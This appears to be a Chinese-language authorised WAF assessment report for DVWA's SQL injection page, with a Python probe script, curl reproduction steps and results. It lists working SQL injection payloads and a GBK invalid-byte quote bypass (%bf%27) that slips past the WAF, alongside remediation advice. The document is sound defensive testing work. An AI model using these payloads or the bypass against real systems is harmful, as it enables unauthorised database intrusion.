# DVWA SQL 注入 WAF 防护评估报告（当前状态）

## 1. 目标与授权

- 目标：`http://192.168.123.172/dvwa/vulnerabilities/sqli/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 测试时间：2026-12-12
- 测试环境：DVWA，前置 Pingora AI WAF，`security=low`
- 登录凭据：`admin / password`（用户提供）
- 说明：DVWA SQLi 页面本身按设计可注入；本报告评估 **WAF 对该页面的防护效果**。

## 2. 结论

- WAF 对 SQL 注入的防护整体有效：常规 payload、注释拆分、大小写、空白变形、双重编码、HPP、`||`/`XOR` 全部 403。
- 存在一个**引号过滤绕过**：`%bf%27`、`%df%27`、`%c0%27`（非法/高位字节 + 单引号）可返回 200 并触发 MySQL 报错。
- 但该绕过**无法完成 SQL 注入**：引号后追加空白、运算符、关键字、注释均被 403，拼不出合法 SQL，无法取数。
- 残留风险：**SQL 错误信息未屏蔽**，绕过引号后可直接看到 MySQL 报错。

## 3. 环境与登录

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| 应用 | DVWA，`security=low` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 系统 | Windows，主机名 `HIMOBRINE` |

登录：GET `/dvwa/login.php` 取 `user_token` → POST 登录；`security=low` 通过 Cookie 设置。

## 4. 防护验证

### 4.1 正常请求

```http
GET /dvwa/vulnerabilities/sqli/?id=1&Submit=Submit
-> 200  First name: admin / Surname: admin
```

### 4.2 已拦截的注入 / 绕过（全部 403）

| 测试 | 结果 |
| --- | --- |
| `id=1'` | 403 |
| `id=1' or 1=1-- -` | 403 |
| `id=-1' union select 1,2-- -` | 403 |
| `id=1 and 1=1` | 403 |
| `id=1' and sleep(3)-- -` | 403 |
| `id=1' order by 2-- -` | 403 |
| `o/**/r`、`un/**/ion sel/**/ect` 注释拆分 | 403 |
| `Or` 大小写、`%09` 制表符 | 403 |
| 双重编码 `%2527` | 403 |
| HPP `id=1&id=1'` | 403 |
| `\|\|`、`XOR` | 403 |

### 4.3 GBK / 非法字节引号绕过（残留）

| 请求 | 结果 |
| --- | --- |
| `id=1%bf%27` | **200 + MySQL 报错** |
| `id=1%df%27` | 200 + MySQL 报错 |
| `id=1%c0%27` | 200 + MySQL 报错 |
| `id=1'` | 403 |

错误回显：

```text
You have an error in your SQL syntax; ... near ''1?''' at line 1
```

## 5. 为什么不能进一步利用

在 `%bf%27` 之后尝试拼接，全部被拦：

| 追加内容 | 结果 |
| --- | --- |
| 空格 / Tab / 换行 / VT / FF / CR / NBSP / NUL | 403 |
| `+` / `,` / `(` / `'` / `=` / `<` / `>` / `|` / `&` / `!` / `~` / `^` / `%` | 403 |
| `or'1'='1` / `and'1'='1` / `xor'1'='1` | 403 |
| `union select ...` | 403 |
| `or(select(1))=1` | 403 |
| `+extractvalue(1,version())` / `+@@version` | 403 |
| `--` / `#` / `/*` 注释 | 403 |
| 纯字母（如 `%27a`） | 200 + 语法错误（无效 SQL） |

没有空白、运算符、关键字或注释，就无法把 `'` 后的内容拼成合法 SQL：
无法做布尔盲注、UNION、报错注入或时间盲注，只能得到语法错误。

## 6. 复现

```bash
# 登录取 token
curl -s -c dvwa.jar "http://192.168.123.172/dvwa/login.php" -o login.html
TOKEN=$(grep -o "name='user_token' value='[a-f0-9]*'" login.html | sed "s/.*value='//;s/'//")
curl -s -b dvwa.jar -c dvwa.jar \
  --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "Login=Login" --data-urlencode "user_token=$TOKEN" \
  "http://192.168.123.172/dvwa/login.php"

# 基线
curl -s -b dvwa.jar \
  "http://192.168.123.172/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit"

# 常规 payload（403）
curl -s -o /dev/null -w "%{http_code}\n" -b dvwa.jar \
  "http://192.168.123.172/dvwa/vulnerabilities/sqli/?id=1%27%20or%201=1--%20-&Submit=Submit"

# GBK 引号绕过（200 + 报错）
curl -s -b dvwa.jar \
  "http://192.168.123.172/dvwa/vulnerabilities/sqli/?id=1%bf%27&Submit=Submit"
```

Cookie 中需带 `security=low`。

## 7. 修复建议

1. **字符集归一化**：先按连接字符集校验/转码，拒绝非法多字节序列（`%bf%27`、`%df%27`、`%c0%27`），再做引号规则。
2. **关闭详细 SQL 报错**：应用层关闭 `display_errors`，统一错误页，避免数据库类型/语法泄露。
3. **保持现有拦截**：空白、运算符、关键字、注释的组合规则继续生效。
4. **应用侧根因**：参数化查询 / 预处理语句，WAF 仅作纵深防御。

## 8. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/dvwa_sqli_probe.py` | 防护测试脚本（附录 A） |
| `report/dvwa_sqli_probe_output.txt` | 脚本运行结果（附录 B） |
| `report/dvwa_sqli_evidence.txt` | 常规拦截用例与 GBK 引号对照 |
| `report/dvwa_sqli_gbk_evidence.txt` | GBK/非法字节后缀、关键字、注释的 403 对照 |
| `report/report.md` | 本报告 |
| `report/report_dvwa_upload_fi_v1.md` | 上一版上传+FI 报告（归档，该链已修复） |

---

## 附录 A：测试脚本 `dvwa_sqli_probe.py`

```python
#!/usr/bin/env python3
"""DVWA SQLi page WAF probe (security=low).

Checks:
  * normal query still works;
  * common SQLi payloads are blocked;
  * the GBK / invalid-byte quote bypass (%bf%27) only yields a SQL error and
    cannot be extended into a valid injection.

Outputs: report/dvwa_sqli_probe_output.txt
"""
import http.cookiejar
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_sqli_probe_output.txt"

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]

CASES = [
    ("baseline", "id=1&Submit=Submit"),
    ("quote", "id=1%27&Submit=Submit"),
    ("or_1=1", "id=1%27%20or%201=1--%20-&Submit=Submit"),
    ("union_select", "id=-1%27%20union%20select%201,2--%20-&Submit=Submit"),
    ("and_1=1", "id=1%20and%201=1&Submit=Submit"),
    ("sleep(3)", "id=1%27%20and%20sleep(3)--%20-&Submit=Submit"),
    ("order_by", "id=1%27%20order%20by%202--%20-&Submit=Submit"),
    ("comment_split_or", "id=1%27%20o%2F**%2Fr%201=1--%20-&Submit=Submit"),
    ("comment_split_union", "id=-1%27%20un%2F**%2Fion%20sel%2F**%2Fect%201,2--%20-&Submit=Submit"),
    ("case_Or", "id=1%27%20Or%201=1--%20-&Submit=Submit"),
    ("tab_or", "id=1%27%09or%091=1--%09-&Submit=Submit"),
    ("double_encode", "id=1%2527&Submit=Submit"),
    ("hpp", "id=1&id=1%27&Submit=Submit"),
    ("pipe", "id=1%27%7C%7C%271%27=%271&Submit=Submit"),
    ("xor", "id=1%27%20XOR%201=1--%20-&Submit=Submit"),
    ("gbk_bf_quote", "id=1%bf%27&Submit=Submit"),
    ("gbk_bf_space", "id=1%bf%27%20&Submit=Submit"),
    ("gbk_bf_or", "id=1%bf%27or%271%27=%271&Submit=Submit"),
    ("gbk_bf_union", "id=-1%bf%27union%20select%201,2--%20-&Submit=Submit"),
    ("gbk_bf_plus", "id=1%bf%27%2B1%2B%27&Submit=Submit"),
    ("gbk_bf_select", "id=1%bf%27or(select(1))=%271&Submit=Submit"),
    ("gbk_bf_comment", "id=1%bf%27--%20&Submit=Submit"),
]


def get(url):
    try:
        with opener.open(url, timeout=20) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_form(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=20) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def main():
    # login
    _, html = get(BASE + "/dvwa/login.php")
    post_form(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })
    # security=low cookie (security.php POST is WAF-blocked)
    cj.set_cookie(http.cookiejar.Cookie(
        version=0, name="security", value="low", port=None, port_specified=False,
        domain="192.168.123.172", domain_specified=True, domain_initial_dot=False,
        path="/", path_specified=True, secure=False, expires=None, discard=True,
        comment=None, comment_url=None, rest={}, rfc2109=False,
    ))

    lines = []
    for name, qs in CASES:
        st, body = get(BASE + "/dvwa/vulnerabilities/sqli/?" + qs)
        text = body.decode("utf-8", "replace")
        if "Request blocked" in text:
            state = "WAF-BLOCKED"
        elif "SQL syntax" in text:
            state = "200+SQL-ERROR"
        else:
            m = re.search(r"First name:\s*([^<]*)", text)
            state = f"200 {m.group(1) if m else '(no row)'}"
        line = f"{name:22} HTTP {st:<3} {state}"
        print(line)
        lines.append(line)

    with open(OUT, "w") as fh:
        fh.write("# DVWA SQLi probe\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()
```

## 附录 B：脚本运行结果

```text
baseline               HTTP 200 200 admin
quote                  HTTP 403 WAF-BLOCKED
or_1=1                 HTTP 403 WAF-BLOCKED
union_select           HTTP 403 WAF-BLOCKED
and_1=1                HTTP 403 WAF-BLOCKED
sleep(3)               HTTP 403 WAF-BLOCKED
order_by               HTTP 403 WAF-BLOCKED
comment_split_or       HTTP 403 WAF-BLOCKED
comment_split_union    HTTP 403 WAF-BLOCKED
case_Or                HTTP 403 WAF-BLOCKED
tab_or                 HTTP 403 WAF-BLOCKED
double_encode          HTTP 403 WAF-BLOCKED
hpp                    HTTP 403 WAF-BLOCKED
pipe                   HTTP 403 WAF-BLOCKED
xor                    HTTP 403 WAF-BLOCKED
gbk_bf_quote           HTTP 200 200+SQL-ERROR
gbk_bf_space           HTTP 403 WAF-BLOCKED
gbk_bf_or              HTTP 403 WAF-BLOCKED
gbk_bf_union           HTTP 403 WAF-BLOCKED
gbk_bf_plus            HTTP 403 WAF-BLOCKED
gbk_bf_select          HTTP 403 WAF-BLOCKED
gbk_bf_comment         HTTP 403 WAF-BLOCKED
```